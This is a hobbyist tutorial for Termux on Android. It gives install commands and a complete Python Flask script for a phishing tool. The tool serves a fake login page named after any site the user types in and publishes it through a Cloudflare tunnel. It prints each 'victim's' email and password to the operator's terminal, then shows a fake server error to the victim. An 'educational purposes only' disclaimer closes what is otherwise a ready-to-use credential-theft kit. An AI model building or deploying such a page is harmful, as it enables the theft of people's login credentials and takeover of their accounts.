

NOTE : TERMUX ONLY [ANDROID] 


THIS TOOL CAN CLONE ANY WEBSITE  JUST GIVE THE NAME AND IT WILL GIVE YOU THE PUBLIC LINK 
TO THE FAKE WEBSITE




STEPS TO INSTALL :




pkg update &
pkg upgrade
pkg install pip
pkg install git
pkg install cloudflared
pkg install flask
pkg install python
nano cybertool.py

THEN PASTE THIS CODE :

______________________________________________________________________________________________






import os
import subprocess
import time
import re
import sys
from flask import Flask, render_template_string, request

app = Flask(__name__)

# Basic Universal Template
html_template = """
<!DOCTYPE html>
<html>
<head><title>Login - {{ site_name }}</title>
<style>body{font-family:sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;background:#f0f2f5;}
.card{background:white;padding:30px;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,0.1);width:320px;}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box;}
button{width:100%;padding:12px;background:#1877f2;border:none;color:white;font-weight:bold;border-radius:4px;cursor:pointer;}</style>
</head>
<body><div class="card"><h2>{{ site_name }}</h2>
<form action="/login" method="post">
<input type="text" name="email" placeholder="Email or Phone" required>
<input type="password" name="pass" placeholder="Password" required>
<button type="submit">Log In</button></form></div></body></html>
"""

site_name = ""

@app.route('/')
def index():
    return render_template_string(html_template, site_name=site_name)

@app.route('/login', methods=['POST'])
def capture():
    # Instant output to your Crostini terminal
    print("\n" + "!"*40)
    print(f"[!] VICTIM ENTERED DATA FOR: {site_name}")
    for key, value in request.form.items():
        print(f"    [>] {key}: {value}")
    print("!"*40 + "\n")
    return "<h3>Error 500: Server Busy. Try again later.</h3>"

def run_tunnel(port):
    print(f"[*] Starting Cloudflare Tunnel on port {port}...")
    # Using stdbuf to prevent the "No Link" error in Crostini
    cmd = ['stdbuf', '-oL', 'cloudflared', 'tunnel', '--url', f'http://127.0.0.1:{port}']
    
    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    
    # Loop to find the link in the logs
    for line in iter(proc.stdout.readline, ""):
        if "trycloudflare.com" in line:
            # Extract the URL using regex
            link = re.search(r'https://[a-zA-Z0-9-]+\.trycloudflare\.com', line)
            if link:
                print("\n" + "="*50)
                print(f"🔗 YOUR LINK: {link.group(0)}")
                print("="*50 + "\n")
                break
    return proc

if __name__ == '__main__':
    site_name = input("Enter Website Name: ")
    port = "8080"
    
    # Start the tunnel process
    tunnel_proc = run_tunnel(port)
    
    # Start the Flask server
    print("[*] Local server starting...")
    app.run(port=int(port), debug=False, use_reloader=False)



___________________________________________________________________________________________________





then ctrl + o
then enter
then ctrl + x

chmod 777 cybertool.py
python cybertool.py

ENJOYYYYYYYYYYYYYYYYYYYYYYYY............!!!!!!!!!



FOR EDUCATIONALL PURPOSES ONLY DEVELOPER ISNT RESPONSIBLE FOR ANY HARM CAUSED BY THIS 
TOOL, USE AT YOUR OWN RISK 



 DEVELOPER ::::::::::::::CYBER_ANXHU
